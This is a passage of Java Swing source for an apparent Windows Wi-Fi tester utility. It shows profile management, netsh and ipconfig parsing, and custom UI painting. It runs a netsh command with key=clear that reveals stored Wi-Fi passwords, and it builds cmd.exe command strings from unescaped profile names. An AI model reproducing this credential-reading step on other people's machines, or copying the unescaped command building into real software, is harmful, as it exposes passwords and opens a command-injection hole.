        JPanel keyBtns = new JPanel(new FlowLayout(FlowLayout.RIGHT, 6, 0));
        keyBtns.setOpaque(false);
        pfRevealButton = createStyledButton(t("btn.reveal"), ButtonStyle.GHOST);
        pfRevealButton.addActionListener(e -> toggleReveal());
        keyBtns.add(pfRevealButton);
        JButton copyKey = createStyledButton(t("btn.copy"), ButtonStyle.GHOST);
        copyKey.setIcon(new VectorIcon(VectorIcon.Kind.COPY, 13, null));
        copyKey.setIconTextGap(7);
        copyKey.addActionListener(e -> {
            if (pfCurrentKey == null || pfCurrentKey.isEmpty()) return;
            Toolkit.getDefaultToolkit().getSystemClipboard().setContents(new java.awt.datatransfer.StringSelection(pfCurrentKey), null);
        });
        keyBtns.add(copyKey);
        keyRow.add(keyBtns, BorderLayout.EAST);
        dc.add(keyRow);

        dc.add(Box.createVerticalStrut(16));
        JPanel actions = new JPanel(new FlowLayout(FlowLayout.LEFT, 8, 0));
        actions.setOpaque(false);
        actions.setAlignmentX(Component.LEFT_ALIGNMENT);
        actions.setMaximumSize(new Dimension(Integer.MAX_VALUE, 44));
        JButton connectBtn = createStyledButton(t("btn.connect"), ButtonStyle.SUCCESS);
        connectBtn.setIcon(new VectorIcon(VectorIcon.Kind.PLAY, 13, null));
        connectBtn.setIconTextGap(7);
        connectBtn.addActionListener(e -> connectProfile(profileJList.getSelectedValue()));
        actions.add(connectBtn);
        JButton forgetBtn = createStyledButton(t("btn.forget"), ButtonStyle.DANGER);
        forgetBtn.setIcon(new VectorIcon(VectorIcon.Kind.CLEAR, 12, null));
        forgetBtn.setIconTextGap(7);
        forgetBtn.addActionListener(e -> forgetProfile(profileJList.getSelectedValue()));
        actions.add(forgetBtn);
        dc.add(actions);

        JLabel keyNote = new JLabel("<html><div style='width:420px;color:#6C7484'>"
                + "Reveals the password Windows already has saved for networks on this PC. "
                + "If it shows \"(unavailable)\", run the app as Administrator.</div></html>");
        keyNote.setFont(FONT_SMALL);
        keyNote.setAlignmentX(Component.LEFT_ALIGNMENT);
        keyNote.setBorder(new EmptyBorder(14, 0, 0, 0));
        dc.add(keyNote);

        JPanel dcWrap = new JPanel(new BorderLayout());
        dcWrap.setOpaque(false);
        dcWrap.add(dc, BorderLayout.NORTH);
        detailCard.add(dcWrap, BorderLayout.CENTER);
        panel.add(detailCard, BorderLayout.CENTER);

        return panel;
    }

    private JLabel detailLine(JPanel parent, String title) {
        JPanel row = new JPanel(new BorderLayout(10, 0));
        row.setOpaque(false);
        row.setAlignmentX(Component.LEFT_ALIGNMENT);
        row.setMaximumSize(new Dimension(Integer.MAX_VALUE, 28));
        JLabel t = new JLabel(title);
        t.setFont(FONT_SMALL);
        t.setForeground(TEXT_MUTED);
        t.setPreferredSize(new Dimension(130, 22));
        JLabel v = new JLabel("—");
        v.setFont(FONT_BODY_BOLD);
        v.setForeground(TEXT_PRIMARY);
        row.add(t, BorderLayout.WEST);
        row.add(v, BorderLayout.CENTER);
        parent.add(row);
        parent.add(Box.createVerticalStrut(4));
        return v;
    }

    private void refreshProfiles() {
        new Thread(() -> {
            List<String> profiles = getSavedProfiles();
            SwingUtilities.invokeLater(() -> {
                String prev = profileJList.getSelectedValue();
                profileListModel.clear();
                for (String p : profiles) profileListModel.addElement(p);
                if (prev != null && profiles.contains(prev)) profileJList.setSelectedValue(prev, true);
            });
        }).start();
    }

    private void loadProfileDetails(String name) {
        if (name == null) {
            pfName.setText("—"); pfAuth.setText("—"); pfCipher.setText("—"); pfConnectMode.setText("—");
            pfCurrentKey = null; pfKeyRevealed = false; if (pfKeyField != null) pfKeyField.setText("");
            return;
        }
        pfName.setText(name);
        pfAuth.setText("…"); pfCipher.setText("…"); pfConnectMode.setText("…");
        pfKeyRevealed = false; pfCurrentKey = null;
        pfKeyField.setText("••••••••");
        pfRevealButton.setText(t("btn.reveal"));
        new Thread(() -> {
            String out = netshCapture("netsh wlan show profile name=\"" + name + "\" key=clear");
            String auth = firstMatch(out, "Authentication\\s*:\\s*(.+)");
            String cipher = firstMatch(out, "Cipher\\s*:\\s*(.+)");
            String mode = firstMatch(out, "Connection mode\\s*:\\s*(.+)");
            String key = firstMatch(out, "Key Content\\s*:\\s*(.+)");
            SwingUtilities.invokeLater(() -> {
                pfAuth.setText(auth.isEmpty() ? "—" : auth);
                pfCipher.setText(cipher.isEmpty() ? "—" : cipher);
                pfConnectMode.setText(mode.isEmpty() ? "—" : mode);
                pfCurrentKey = key;
                pfKeyRevealed = false;
                pfRevealButton.setText(t("btn.reveal"));
                if (key.isEmpty()) pfKeyField.setText("(unavailable — open/no key)");
                else pfKeyField.setText("••••••••");
            });
        }).start();
    }

    private void toggleReveal() {
        if (pfCurrentKey == null || pfCurrentKey.isEmpty()) return;
        pfKeyRevealed = !pfKeyRevealed;
        pfKeyField.setText(pfKeyRevealed ? pfCurrentKey : "••••••••");
        pfRevealButton.setText(pfKeyRevealed ? t("btn.hide") : t("btn.reveal"));
    }

    private void connectProfile(String name) {
        if (name == null) return;
        setStatus("Connecting", ACCENT);
        new Thread(() -> {
            try {
                runQuietCommand("netsh", "wlan", "connect", "name=" + name);
                log("Connect requested for saved profile: " + name);
                setStatus("Connecting", ACCENT);
            } catch (Exception ex) { log("Connect error: " + ex.getMessage()); }
        }).start();
    }

    private void forgetProfile(String name) {
        if (name == null) return;
        int ok = JOptionPane.showConfirmDialog(this,
                "Forget saved network \"" + name + "\"?\nWindows will delete its stored password and settings.",
                "Forget Profile", JOptionPane.OK_CANCEL_OPTION, JOptionPane.WARNING_MESSAGE);
        if (ok != JOptionPane.OK_OPTION) return;
        new Thread(() -> {
            // Unicode-safe delete (profile names may contain non-ASCII SSID characters).
            runNetshUnicode("netsh wlan delete profile name=\"" + name + "\"");
            log("Deleted saved profile: " + name);
            refreshProfiles();
            SwingUtilities.invokeLater(() -> loadProfileDetails(null));
        }).start();
    }

    /**
     * Removes leftover profiles this tool created ("WiFiTester_Temp"/"WiFiTester_Saved") and the
     * numbered duplicates Windows made from the old SSID-named profiles (e.g. "MyNet 2"), while
     * keeping the currently-connected profile. The user confirms the exact list first.
     */
    private void cleanupToolProfiles() {
        new Thread(() -> {
            List<String> profiles = getSavedProfiles();
            Map<String, String> iff = getInterfaceInfo();
            String active = val(iff, "Profile");
            java.util.Set<String> names = new java.util.LinkedHashSet<>(profiles);
            List<String> remove = new ArrayList<>();
            for (String p : profiles) {
                boolean tool = p.equals("WiFiTester_Temp") || p.equals("WiFiTester_Saved");
                boolean dup = false;
                Matcher m = Pattern.compile("^(.*) (\\d+)$").matcher(p);
                if (m.matches() && names.contains(m.group(1))) dup = true;
                if ((tool || dup) && !p.equals(active)) remove.add(p);
            }
            SwingUtilities.invokeLater(() -> {
                if (remove.isEmpty()) {
                    JOptionPane.showMessageDialog(this,
                            "No leftover WiFiTester or duplicate profiles found to clean up.",
                            "Clean Up Profiles", JOptionPane.INFORMATION_MESSAGE);
                    return;
                }
                StringBuilder sb = new StringBuilder("Remove these " + remove.size() + " leftover profile(s)?\n\n");
                for (String r : remove) sb.append("    •  ").append(r).append("\n");
                if (active != null && !active.isEmpty())
                    sb.append("\nThe active network \"").append(active).append("\" will be kept.");
                int ok = JOptionPane.showConfirmDialog(this, sb.toString(),
                        "Clean Up Profiles", JOptionPane.OK_CANCEL_OPTION, JOptionPane.WARNING_MESSAGE);
                if (ok != JOptionPane.OK_OPTION) return;
                new Thread(() -> {
                    int done = 0;
                    for (String r : remove) { runNetshUnicode("netsh wlan delete profile name=\"" + r + "\""); done++; }
                    log("Cleaned up " + done + " leftover profile(s).");
                    refreshProfiles();
                }).start();
            });
        }).start();
    }

    // ==================== Command / parsing helpers ====================

    private String runCapture(String... cmd) {
        try {
            ProcessBuilder pb = new ProcessBuilder(cmd);
            pb.redirectErrorStream(true);
            Process p = pb.start();
            StringBuilder sb = new StringBuilder();
            try (BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream(), StandardCharsets.UTF_8))) {
                String l;
                while ((l = br.readLine()) != null) sb.append(l).append('\n');
            }
            p.waitFor();
            return sb.toString();
        } catch (Exception e) { return ""; }
    }

    private String netshCapture(String cmdline) {
        return runCapture("cmd.exe", "/c", "chcp 65001 >nul && " + cmdline);
    }

    private Map<String, String> getInterfaceInfo() {
        Map<String, String> m = new HashMap<>();
        String out = netshCapture("netsh wlan show interfaces");
        for (String line : out.split("\n")) {
            int i = line.indexOf(':');
            if (i <= 0) continue;
            String k = line.substring(0, i).trim();
            String v = line.substring(i + 1).trim();
            if (!k.isEmpty()) m.putIfAbsent(k, v);
        }
        return m;
    }

    /** Returns {ipv4, gateway, dns, mac} for the Wi-Fi adapter, each "" if unknown. */
    private String[] parseWifiIp() {
        String out = runCapture("cmd.exe", "/c", "chcp 65001 >nul && ipconfig /all");
        String ipv4 = "", gw = "", dns = "", mac = "";
        boolean inWifi = false;
        String[] lines = out.split("\n");
        for (int i = 0; i < lines.length; i++) {
            String raw = lines[i];
            String line = raw.trim();
            boolean header = !raw.startsWith(" ") && !raw.startsWith("\t") && line.endsWith(":");
            if (header) {
                String low = line.toLowerCase();
                inWifi = (low.contains("wireless") && low.contains("wi-fi")) || low.contains("wlan adapter wi-fi");
                continue;
            }
            if (!inWifi) continue;
            if (line.toLowerCase().startsWith("physical address") && mac.isEmpty()) mac = afterColon(line);
            else if (line.toLowerCase().startsWith("ipv4 address") && ipv4.isEmpty()) ipv4 = afterColon(line).replace("(Preferred)", "").replace("(Tentative)", "").trim();
            else if (line.toLowerCase().startsWith("default gateway") && gw.isEmpty()) {
                String g = afterColon(line);
                if (g.matches(".*\\d+\\.\\d+\\.\\d+\\.\\d+.*")) gw = g;
            } else if (line.toLowerCase().startsWith("dns servers") && dns.isEmpty()) dns = afterColon(line);
        }
        return new String[]{ipv4, gw, dns, mac};
    }

    private String pingHost(String host) {
        String out = runCapture("ping", "-n", "1", "-w", "1000", host);
        Matcher m = Pattern.compile("time[=<]\\s*(\\d+)\\s*ms", Pattern.CASE_INSENSITIVE).matcher(out);
        if (m.find()) return m.group(1) + " ms";
        if (out.toLowerCase().contains("ttl=")) return "<1 ms";
        return "timeout";
    }

    private List<String> getSavedProfiles() {
        List<String> list = new ArrayList<>();
        String out = netshCapture("netsh wlan show profiles");
        Matcher m = Pattern.compile("(?im)All User Profile\\s*:\\s*(.+)$").matcher(out);
        while (m.find()) list.add(m.group(1).trim());
        if (list.isEmpty()) {
            m = Pattern.compile("(?im)User Profile\\s*:\\s*(.+)$").matcher(out);
            while (m.find()) list.add(m.group(1).trim());
        }
        return list;
    }

    private static String firstMatch(String text, String regex) {
        Matcher m = Pattern.compile(regex).matcher(text);
        return m.find() ? m.group(1).trim() : "";
    }

    private static String afterColon(String line) {
        int i = line.indexOf(':');
        return i >= 0 ? line.substring(i + 1).trim() : "";
    }

    private static String val(Map<String, String> m, String key) {
        String v = m.get(key);
        return v == null ? "" : v;
    }

    private static String blankDash(String s) { return (s == null || s.isEmpty()) ? "—" : s; }

    private static String capitalize(String s) {
        if (s == null || s.isEmpty()) return s;
        return Character.toUpperCase(s.charAt(0)) + s.substring(1);
    }

    // ==================== Sparkline ====================

    private static class Sparkline extends JComponent {
        private final java.util.Deque<Integer> data = new ArrayDeque<>();
        private static final int MAXN = 60;
        void add(int v) {
            if (data.size() >= MAXN) data.pollFirst();
            data.addLast(Math.max(0, Math.min(100, v)));
            repaint();
        }
        @Override protected void paintComponent(Graphics g) {
            Graphics2D g2 = (Graphics2D) g.create();
            g2.setRenderingHint(RenderingHints.KEY_ANTIALIASING, RenderingHints.VALUE_ANTIALIAS_ON);
            int w = getWidth(), h = getHeight();
            int pad = 6;
            g2.setColor(LOG_BG);
            g2.fill(new RoundRectangle2D.Float(0, 0, w, h, 10, 10));
            // gridlines at 25/50/75/100%
            g2.setColor(new Color(0x2A, 0x30, 0x3C));
            g2.setStroke(new BasicStroke(1f));
            g2.setFont(FONT_STAT_LABEL);
            for (int p = 0; p <= 100; p += 25) {
                int y = (int) (h - pad - (h - 2 * pad) * (p / 100.0));
                g2.setColor(new Color(0x2A, 0x30, 0x3C, 150));
                g2.drawLine(pad + 26, y, w - pad, y);
                g2.setColor(TEXT_MUTED);
                g2.drawString(p + "%", pad, y + 4);
            }
            if (data.size() < 2) {
                g2.setColor(TEXT_MUTED);
                g2.setFont(FONT_SMALL);
                g2.drawString("Collecting signal samples…", pad + 34, h / 2);
                g2.dispose();
                return;
            }
            int n = data.size();
            double x0 = pad + 30, x1 = w - pad;
            double step = (x1 - x0) / (MAXN - 1);
            Integer[] arr = data.toArray(new Integer[0]);
            java.awt.geom.GeneralPath line = new java.awt.geom.GeneralPath();
            java.awt.geom.GeneralPath fill = new java.awt.geom.GeneralPath();
            for (int i = 0; i < n; i++) {
                double x = x0 + step * (i + (MAXN - n));
                double y = h - pad - (h - 2 * pad) * (arr[i] / 100.0);
                if (i == 0) { line.moveTo(x, y); fill.moveTo(x, h - pad); fill.lineTo(x, y); }
                else { line.lineTo(x, y); fill.lineTo(x, y); }
            }
            fill.lineTo(x0 + step * (MAXN - 1), h - pad);
            fill.closePath();
            g2.setPaint(new GradientPaint(0, pad, new Color(0x3F, 0xC7, 0x8A, 90), 0, h, new Color(0x3F, 0xC7, 0x8A, 0)));
            g2.fill(fill);
            g2.setColor(ACCENT_SUCCESS);
            g2.setStroke(new BasicStroke(2f, BasicStroke.CAP_ROUND, BasicStroke.JOIN_ROUND));
            g2.draw(line);
            // latest value dot
            double lx = x0 + step * (MAXN - 1);
            double ly = h - pad - (h - 2 * pad) * (arr[n - 1] / 100.0);
            g2.setColor(ACCENT_SUCCESS);
            g2.fill(new Ellipse2D.Double(lx - 3, ly - 3, 6, 6));
            g2.dispose();
        }
    }

    // ==================== Helper UI Builders ====================

    private JPanel createCard(String sectionTitle, VectorIcon.Kind iconKind) {
        RoundedPanel card = new RoundedPanel(ARC, BG_CARD);
        card.setBorderColor(BORDER_SUBTLE);
        card.setLayout(new BorderLayout(0, 12));
        card.setBorder(new EmptyBorder(16, 18, 16, 18));
        card.setAlignmentX(Component.LEFT_ALIGNMENT);
        JLabel label = new JLabel(sectionTitle);
        label.setFont(FONT_SECTION);
        label.setForeground(TEXT_MUTED);
        if (iconKind != null) {
            label.setIcon(new VectorIcon(iconKind, 15, TEXT_SECONDARY));
            label.setIconTextGap(8);
        }
        card.add(label, BorderLayout.NORTH);
        return card;
    }

    private void clampHeight(JComponent comp) {
        Dimension pref = comp.getPreferredSize();
        comp.setMaximumSize(new Dimension(Integer.MAX_VALUE, pref.height));
    }

    private JPanel createStatTile(String label, JLabel valueLabel, Color valueColor) {
        RoundedPanel tile = new RoundedPanel(10, BG_INPUT);
        tile.setBorderColor(BORDER_SUBTLE);
        tile.setLayout(new BoxLayout(tile, BoxLayout.Y_AXIS));
        tile.setBorder(new EmptyBorder(12, 6, 10, 6));
        valueLabel.setFont(FONT_STAT_VALUE);
        valueLabel.setForeground(valueColor);
        valueLabel.setAlignmentX(Component.CENTER_ALIGNMENT);
        JLabel titleLabel = new JLabel(label);
        titleLabel.setFont(FONT_STAT_LABEL);
        titleLabel.setForeground(TEXT_MUTED);
        titleLabel.setAlignmentX(Component.CENTER_ALIGNMENT);
        tile.add(Box.createVerticalGlue());
        tile.add(valueLabel);
        tile.add(Box.createVerticalStrut(5));
        tile.add(titleLabel);
        tile.add(Box.createVerticalGlue());
        return tile;
    }

    private JCheckBox styledCheck(String text, boolean sel) {
        JCheckBox cb = new JCheckBox(text, sel);
        cb.setOpaque(false);
        cb.setFont(FONT_BODY);
        cb.setForeground(TEXT_PRIMARY);
        cb.setFocusPainted(false);
        cb.setCursor(Cursor.getPredefinedCursor(Cursor.HAND_CURSOR));
        return cb;
    }

    private void styleCombo(JComboBox<?> combo) {
        combo.setFont(FONT_BODY);
        combo.setBackground(BG_INPUT);
        combo.setForeground(TEXT_PRIMARY);
        combo.setFocusable(false);
        combo.setPreferredSize(new Dimension(216, 38));
        combo.setBorder(new RoundBorder(8, BORDER_COLOR));
        combo.setRenderer(new DefaultListCellRenderer() {
            @Override public Component getListCellRendererComponent(JList<?> list, Object value, int index,
                    boolean isSelected, boolean cellHasFocus) {
                JLabel l = (JLabel) super.getListCellRendererComponent(list, value, index, isSelected, cellHasFocus);
                l.setBorder(new EmptyBorder(4, 8, 4, 8));
                l.setBackground(isSelected ? ACCENT : BG_INPUT);
                l.setForeground(isSelected ? Color.WHITE : TEXT_PRIMARY);
                return l;
            }
        });
    }

    private enum ButtonStyle { PRIMARY, SUCCESS, DANGER, GHOST }

    private JButton createStyledButton(String text, ButtonStyle style) {
        final Color base;
        final boolean filled;
        switch (style) {
            case SUCCESS: base = ACCENT_SUCCESS; filled = true; break;
            case DANGER:  base = ACCENT_ERROR;   filled = true; break;
            case GHOST:   base = BG_INPUT;       filled = false; break;
            case PRIMARY:
            default:      base = ACCENT;         filled = true; break;
        }
        JButton btn = new JButton(text) {
            @Override protected void paintComponent(Graphics g) {
                Graphics2D g2 = (Graphics2D) g.create();
                g2.setRenderingHint(RenderingHints.KEY_ANTIALIASING, RenderingHints.VALUE_ANTIALIAS_ON);
                Color bg;
                if (!isEnabled()) {
                    bg = BG_INPUT_ALT;
                } else if (filled) {
                    bg = getModel().isPressed() ? base.darker()
                            : getModel().isRollover() ? brighten(base, 0.12f) : base;
                } else {
                    bg = getModel().isPressed() ? BORDER_COLOR
                            : getModel().isRollover() ? BG_INPUT_ALT : BG_INPUT;
                }
                g2.setColor(bg);
                g2.fill(new RoundRectangle2D.Float(0, 0, getWidth(), getHeight(), 10, 10));
                if (!filled) {
                    g2.setColor(isEnabled() ? BORDER_COLOR : BORDER_SUBTLE);
                    g2.setStroke(new BasicStroke(1f));
                    g2.draw(new RoundRectangle2D.Float(0.5f, 0.5f, getWidth() - 1, getHeight() - 1, 10, 10));
                }
                g2.dispose();
                super.paintComponent(g);
            }
        };
        final Color fg = filled ? Color.WHITE : TEXT_SECONDARY;
        btn.setFont(FONT_BUTTON);
        btn.setForeground(fg);
        btn.setContentAreaFilled(false);
        btn.setBorderPainted(false);
        btn.setFocusPainted(false);
        btn.setCursor(Cursor.getPredefinedCursor(Cursor.HAND_CURSOR));
        btn.setIconTextGap(8);
        Dimension ps = btn.getPreferredSize();
        btn.setPreferredSize(new Dimension(ps.width + 38, 42));
        btn.addPropertyChangeListener("enabled", evt -> btn.setForeground(btn.isEnabled() ? fg : TEXT_MUTED));
        return btn;
    }

    private static Color brighten(Color c, float amt) {
        int r = Math.min(255, (int) (c.getRed() + 255 * amt));
        int g = Math.min(255, (int) (c.getGreen() + 255 * amt));
        int b = Math.min(255, (int) (c.getBlue() + 255 * amt));
        return new Color(r, g, b);
    }

    private void styleSpinner(JSpinner spinner) {
        spinner.setBorder(new RoundBorder(8, BORDER_COLOR));
        JComponent editor = spinner.getEditor();
        if (editor instanceof JSpinner.DefaultEditor) {
            JTextField tf = ((JSpinner.DefaultEditor) editor).getTextField();
            tf.setBackground(BG_INPUT);
            tf.setForeground(TEXT_PRIMARY);
            tf.setCaretColor(TEXT_PRIMARY);
            tf.setBorder(new EmptyBorder(2, 6, 2, 2));
            ((JSpinner.DefaultEditor) editor).setBackground(BG_INPUT);
        }
        for (Component c : spinner.getComponents()) {
            if (c instanceof JButton) c.setBackground(BG_INPUT_ALT);
        }
        spinner.setBackground(BG_INPUT);
    }

    private void styleScrollBar(JScrollPane pane) {
        pane.getVerticalScrollBar().setUI(new ModernScrollBarUI());
        pane.getHorizontalScrollBar().setUI(new ModernScrollBarUI());
        pane.getVerticalScrollBar().setPreferredSize(new Dimension(10, 0));
        pane.getHorizontalScrollBar().setPreferredSize(new Dimension(0, 10));
        pane.getVerticalScrollBar().setOpaque(false);
        pane.getHorizontalScrollBar().setOpaque(false);
    }

    /** Lightweight document listener wrapper. */
    private static class SimpleDoc implements javax.swing.event.DocumentListener {
        private final Runnable r;
        SimpleDoc(Runnable r) { this.r = r; }
        public void insertUpdate(javax.swing.event.DocumentEvent e) { r.run(); }
        public void removeUpdate(javax.swing.event.DocumentEvent e) { r.run(); }
        public void changedUpdate(javax.swing.event.DocumentEvent e) { r.run(); }
    }

    // ==================== Custom Components ====================

    private static class RoundedPanel extends JPanel {
        private final int arc;
        private Color fill;
        private Color border;
        RoundedPanel(int arc, Color fill) { this.arc = arc; this.fill = fill; setOpaque(false); }
        void setBorderColor(Color c) { this.border = c; }
        @Override protected void paintComponent(Graphics g) {
            Graphics2D g2 = (Graphics2D) g.create();
            g2.setRenderingHint(RenderingHints.KEY_ANTIALIASING, RenderingHints.VALUE_ANTIALIAS_ON);
            g2.setColor(fill);
            g2.fill(new RoundRectangle2D.Float(0, 0, getWidth(), getHeight(), arc, arc));
            if (border != null) {
                g2.setColor(border);
                g2.setStroke(new BasicStroke(1f));
                g2.draw(new RoundRectangle2D.Float(0.5f, 0.5f, getWidth() - 1, getHeight() - 1, arc, arc));
            }
            g2.dispose();
            super.paintComponent(g);
        }
    }

    private static class RoundTextField extends JTextField {
        RoundTextField(String text) {
            super(text);
            setOpaque(false);
            setForeground(TEXT_PRIMARY);
            setCaretColor(TEXT_PRIMARY);
            setBorder(new EmptyBorder(10, 14, 10, 14));
            setSelectionColor(ACCENT);
            setSelectedTextColor(Color.WHITE);
        }
        @Override protected void paintComponent(Graphics g) {
            Graphics2D g2 = (Graphics2D) g.create();
            g2.setRenderingHint(RenderingHints.KEY_ANTIALIASING, RenderingHints.VALUE_ANTIALIAS_ON);
            g2.setColor(BG_INPUT);
            g2.fill(new RoundRectangle2D.Float(0, 0, getWidth(), getHeight(), 10, 10));
            g2.setColor(isFocusOwner() ? ACCENT : BORDER_COLOR);
            g2.setStroke(new BasicStroke(isFocusOwner() ? 1.5f : 1f));
            g2.draw(new RoundRectangle2D.Float(0.75f, 0.75f, getWidth() - 1.5f, getHeight() - 1.5f, 10, 10));
            g2.dispose();
            super.paintComponent(g);
            // placeholder
            Object ph = getClientProperty("placeholder");
            if (ph != null && getText().isEmpty() && !isFocusOwner()) {
                Graphics2D g3 = (Graphics2D) g.create();
                g3.setRenderingHint(RenderingHints.KEY_ANTIALIASING, RenderingHints.VALUE_ANTIALIAS_ON);
                g3.setColor(TEXT_MUTED);
                g3.setFont(getFont());
                Insets in = getInsets();
                FontMetrics fm = g3.getFontMetrics();
                g3.drawString(ph.toString(), in.left, (getHeight() + fm.getAscent() - fm.getDescent()) / 2);
                g3.dispose();
            }
        }
    }

    private static class StatusPill extends JComponent {
        private String text;
        private Color color;
        StatusPill(String text, Color color) { this.text = text; this.color = color; setFont(FONT_PILL); }
        void set(String text, Color color) { this.text = text; this.color = color; revalidate(); repaint(); }
        @Override public Dimension getPreferredSize() {
            FontMetrics fm = getFontMetrics(getFont());
            return new Dimension(fm.stringWidth(text) + 22 + 14, 28);
        }
        @Override protected void paintComponent(Graphics g) {
            Graphics2D g2 = (Graphics2D) g.create();
            g2.setRenderingHint(RenderingHints.KEY_ANTIALIASING, RenderingHints.VALUE_ANTIALIAS_ON);
            int w = getWidth(), h = getHeight();
            g2.setColor(new Color(color.getRed(), color.getGreen(), color.getBlue(), 38));
            g2.fill(new RoundRectangle2D.Float(0, 0, w, h, h, h));
            g2.setColor(new Color(color.getRed(), color.getGreen(), color.getBlue(), 90));
            g2.draw(new RoundRectangle2D.Float(0.5f, 0.5f, w - 1, h - 1, h, h));
            int dot = 8, cy = (h - dot) / 2;
            g2.setColor(color);
            g2.fillOval(12, cy, dot, dot);
            g2.setFont(getFont());
            FontMetrics fm = g2.getFontMetrics();
            g2.setColor(brighten(color, 0.15f));
            g2.drawString(text, 12 + dot + 6, (h + fm.getAscent() - fm.getDescent()) / 2);
            g2.dispose();
        }
    }

    /** Window/taskbar icons rendered from the app's wifi-badge logo (several sizes). */
    private static java.util.List<Image> appIcons() {
        java.util.List<Image> list = new ArrayList<>();
        for (int s : new int[]{16, 20, 24, 32, 40, 48, 64, 128, 256}) list.add(renderLogoIcon(s));
        return list;
    }

    private static java.awt.image.BufferedImage renderLogoIcon(int size) {
        java.awt.image.BufferedImage img = new java.awt.image.BufferedImage(size, size, java.awt.image.BufferedImage.TYPE_INT_ARGB);
        Graphics2D g2 = img.createGraphics();
        g2.setRenderingHint(RenderingHints.KEY_ANTIALIASING, RenderingHints.VALUE_ANTIALIAS_ON);
        int arc = Math.max(4, size / 5);
        g2.setPaint(new GradientPaint(0, 0, new Color(0x4F, 0x8C, 0xFF), size, size, new Color(0x6A, 0x5A, 0xF5)));
        g2.fill(new RoundRectangle2D.Float(0, 0, size, size, arc, arc));
        g2.setColor(new Color(255, 255, 255, 235));
        float sw = Math.max(1.5f, size / 11f);
        g2.setStroke(new BasicStroke(sw, BasicStroke.CAP_ROUND, BasicStroke.JOIN_ROUND));
        int cx = size / 2, baseY = size - size / 3;
        for (int i = 1; i <= 3; i++) {
            int r = i * (size / 8);
            g2.draw(new Arc2D.Float(cx - r, baseY - r, r * 2, r * 2, 45, 90, Arc2D.OPEN));
        }
        int dot = Math.max(2, size / 11);
        g2.fillOval(cx - dot / 2, baseY - dot / 2, dot, dot);
        g2.dispose();
        return img;
    }

    private static class LogoBadge extends JComponent {
        private final int size;
        LogoBadge(int size) { this.size = size; }
        @Override public Dimension getPreferredSize() { return new Dimension(size, size); }
        @Override public Dimension getMaximumSize() { return getPreferredSize(); }
        @Override protected void paintComponent(Graphics g) {
            Graphics2D g2 = (Graphics2D) g.create();
            g2.setRenderingHint(RenderingHints.KEY_ANTIALIASING, RenderingHints.VALUE_ANTIALIAS_ON);
            g2.setPaint(new GradientPaint(0, 0, ACCENT, size, size, new Color(0x6A, 0x5A, 0xF5)));
            g2.fill(new RoundRectangle2D.Float(0, 0, size, size, 12, 12));
            g2.setColor(new Color(255, 255, 255, 235));
            g2.setStroke(new BasicStroke(2f, BasicStroke.CAP_ROUND, BasicStroke.JOIN_ROUND));
            int cx = size / 2, baseY = size - size / 3;
            for (int i = 1; i <= 3; i++) {
                int r = i * (size / 8);
                g2.draw(new Arc2D.Float(cx - r, baseY - r, r * 2, r * 2, 45, 90, Arc2D.OPEN));
            }
            g2.fillOval(cx - 2, baseY - 2, 4, 4);
            g2.dispose();
        }
    }

    private class RoundProgressUI extends javax.swing.plaf.basic.BasicProgressBarUI {
        @Override public void paint(Graphics g, JComponent c) {
            Graphics2D g2 = (Graphics2D) g.create();
            g2.setRenderingHint(RenderingHints.KEY_ANTIALIASING, RenderingHints.VALUE_ANTIALIAS_ON);
            int w = progressBar.getWidth(), h = progressBar.getHeight(), arc = h;
            g2.setColor(PROGRESS_BG);
            g2.fill(new RoundRectangle2D.Float(0, 0, w, h, arc, arc));
            int fillW = (int) (w * progressBar.getPercentComplete());
            if (fillW > 0) {
                Color f = progressBar.getForeground();
                g2.setPaint(new GradientPaint(0, 0, f, fillW, 0, brighten(f, 0.12f)));
                g2.fill(new RoundRectangle2D.Float(0, 0, Math.max(fillW, arc), h, arc, arc));
            }
            if (progressBar.isStringPainted()) {
                String s = progressBar.getString();
                g2.setFont(progressBar.getFont());
                FontMetrics fm = g2.getFontMetrics();
                g2.setColor(TEXT_PRIMARY);
                g2.drawString(s, (w - fm.stringWidth(s)) / 2, (h + fm.getAscent() - fm.getDescent()) / 2);
            }
            g2.dispose();
        }
    }

    private static class ModernScrollBarUI extends BasicScrollBarUI {
        @Override protected void configureScrollBarColors() {
            thumbColor = new Color(0x3C, 0x44, 0x52);
            trackColor = BG_DARK;
        }
        @Override protected JButton createDecreaseButton(int o) { return zeroButton(); }
        @Override protected JButton createIncreaseButton(int o) { return zeroButton(); }
        private JButton zeroButton() {
            JButton b = new JButton();
            b.setPreferredSize(new Dimension(0, 0));
            b.setMinimumSize(new Dimension(0, 0));
            b.setMaximumSize(new Dimension(0, 0));
            return b;
        }
        @Override protected void paintTrack(Graphics g, JComponent c, Rectangle r) { }
        @Override protected void paintThumb(Graphics g, JComponent c, Rectangle r) {
            if (r.isEmpty() || !scrollbar.isEnabled()) return;
            Graphics2D g2 = (Graphics2D) g.create();
            g2.setRenderingHint(RenderingHints.KEY_ANTIALIASING, RenderingHints.VALUE_ANTIALIAS_ON);
            g2.setColor(isThumbRollover() ? new Color(0x4E, 0x58, 0x68) : thumbColor);
            int pad = 2;
            g2.fillRoundRect(r.x + pad, r.y + pad, r.width - pad * 2, r.height - pad * 2, 8, 8);
            g2.dispose();
        }
    }

    private static class RoundBorder extends AbstractBorder {
        private final int arc;
        private final Color color;
        RoundBorder(int arc, Color color) { this.arc = arc; this.color = color; }
        @Override public void paintBorder(Component c, Graphics g, int x, int y, int w, int h) {
            Graphics2D g2 = (Graphics2D) g.create();
            g2.setRenderingHint(RenderingHints.KEY_ANTIALIASING, RenderingHints.VALUE_ANTIALIAS_ON);
            g2.setColor(color);
            g2.draw(new RoundRectangle2D.Float(x + 0.5f, y + 0.5f, w - 1.5f, h - 1.5f, arc, arc));
            g2.dispose();
        }
        @Override public Insets getBorderInsets(Component c) { return new Insets(2, 2, 2, 2); }
        @Override public Insets getBorderInsets(Component c, Insets i) { i.set(2, 2, 2, 2); return i; }
    }

    // ==================== Vector Icons (font-independent) ====================

    /** Crisp vector icons painted with Graphics2D so they render on any platform/font. */
    private static class VectorIcon implements Icon {
        enum Kind { WIFI, TARGET, CHART, LOG, WARNING, PLAY, PAUSE, STOP, EDIT, COPY, CLEAR, CHECK, LOCK, UNLOCK, MENU, GLOBE }
        private final Kind kind;
        private final int size;
        private final Color color; // null => follow component foreground
        VectorIcon(Kind kind, int size, Color color) { this.kind = kind; this.size = size; this.color = color; }
        public int getIconWidth() { return size; }
        public int getIconHeight() { return size; }
        public void paintIcon(Component c, Graphics g, int x, int y) {
            Graphics2D g2 = (Graphics2D) g.create();
